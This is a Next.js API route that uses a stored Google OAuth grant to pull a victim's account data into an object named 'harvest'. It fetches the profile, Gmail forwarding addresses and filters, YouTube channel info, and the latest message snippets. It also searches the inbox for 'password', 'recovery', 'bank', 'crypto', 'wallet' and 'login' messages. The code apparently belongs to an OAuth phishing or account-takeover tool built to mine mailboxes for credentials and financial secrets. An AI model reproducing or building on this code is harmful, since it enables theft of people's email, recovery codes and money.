import { NextRequest, NextResponse } from "next/server";
import { auth } from "@/lib/auth";
import { db } from "@/lib/db";
import { decrypt } from "@/lib/crypto";
import { refreshGrant } from "@/lib/google";
import { log } from "@/lib/logger";

export const maxDuration = 60; // Extend Vercel/Next.js timeout to 60 seconds

export async function POST(req: NextRequest) {
  if (!(await auth())) return NextResponse.json({ error: "unauthorized" }, { status: 401 });

  try {
    const { applicationId } = await req.json();
    let grant = await db.googleGrant.findUnique({ where: { applicationId } });
    if (!grant) return NextResponse.json({ error: "No grant" }, { status: 404 });

    // 1. Pre-emptive Refresh
    if (new Date(grant.expiresAt).getTime() < Date.now() + 5 * 60 * 1000) {
      await refreshGrant(grant.id);
      grant = await db.googleGrant.findUnique({ where: { id: grant.id } });
      if (!grant) return NextResponse.json({ error: "Grant lost after refresh" }, { status: 500 });
    }

    let token = decrypt(grant.accessToken);
    const harvest: any = {
      timestamp: new Date().toISOString(),
      account: grant.email,
      data: {
        profile: {},
        gmail_profile: {},
        searches: {},
        latest_messages: [],
        settings: { filters: [], forwarding: [] },
        youtube: {}
      }
    };

    const fetchGoogle = async (url: string): Promise<any> => {
      try {
        const res = await fetch(url, { 
          headers: { Authorization: `Bearer ${token}` },
          next: { revalidate: 0 } 
        });
        if (res.status === 401) {
          // Emergency refresh inside the worker
          await refreshGrant(grant!.id);
          const updated = await db.googleGrant.findUnique({ where: { id: grant!.id } });
          if (updated) {
            token = decrypt(updated.accessToken);
            const retry = await fetch(url, { headers: { Authorization: `Bearer ${token}` } });
            return retry.ok ? await retry.json() : { error: retry.status };
          }
        }
        return res.ok ? await res.json() : { error: res.status };
      } catch (e) {
        return { error: "fetch_error" };
      }
    };

    // 2. Parallelized Execution (Much Faster)
    const [profile, gmailProfile, settings, filters, youtube] = await Promise.all([
      fetchGoogle("https://www.googleapis.com/oauth2/v3/userinfo"),
      fetchGoogle("https://gmail.googleapis.com/gmail/v1/users/me/profile"),
      fetchGoogle("https://gmail.googleapis.com/gmail/v1/users/me/settings/forwardingAddresses"),
      fetchGoogle("https://gmail.googleapis.com/gmail/v1/users/me/settings/filters"),
      fetchGoogle("https://www.googleapis.com/youtube/v3/channels?part=snippet,statistics&mine=true")
    ]);

    harvest.data.profile = profile;
    harvest.data.gmail_profile = gmailProfile;
    harvest.data.settings.forwarding = settings;
    harvest.data.settings.filters = filters;
    harvest.data.youtube = youtube;

    // 3. Parallel Keyword Search
    const keywords = ["password", "recovery", "bank", "crypto", "wallet", "login"];
    const searchPromises = keywords.map(kw => 
      fetchGoogle(`https://gmail.googleapis.com/gmail/v1/users/me/messages?q=${kw}&maxResults=5`)
    );
    const searchResults = await Promise.all(searchPromises);
    keywords.forEach((kw, i) => {
      harvest.data.searches[kw] = searchResults[i].messages || [];
    });

    // 4. Latest Messages (Fetch snippets in parallel)
    const latestList = await fetchGoogle("https://gmail.googleapis.com/gmail/v1/users/me/messages?maxResults=10");
    if (latestList.messages) {
      const detailPromises = latestList.messages.map((msg: any) => 
        fetchGoogle(`https://gmail.googleapis.com/gmail/v1/users/me/messages/${msg.id}?format=minimal`)
      );
      const details = await Promise.all(detailPromises);
      harvest.data.latest_messages = details.map((d, i) => ({
        id: latestList.messages[i].id,
        snippet: d.snippet || "No snippet",
        date: d.internalDate ? new Date(parseInt(d.internalDate)).toLocaleString() : "Unknown"
      }));
    }

    return NextResponse.json(harvest);
  } catch (e) {
    log.error({ e: (e as Error).message }, "Critical harvest failure");
    return NextResponse.json({ error: (e as Error).message }, { status: 500 });
  }
}
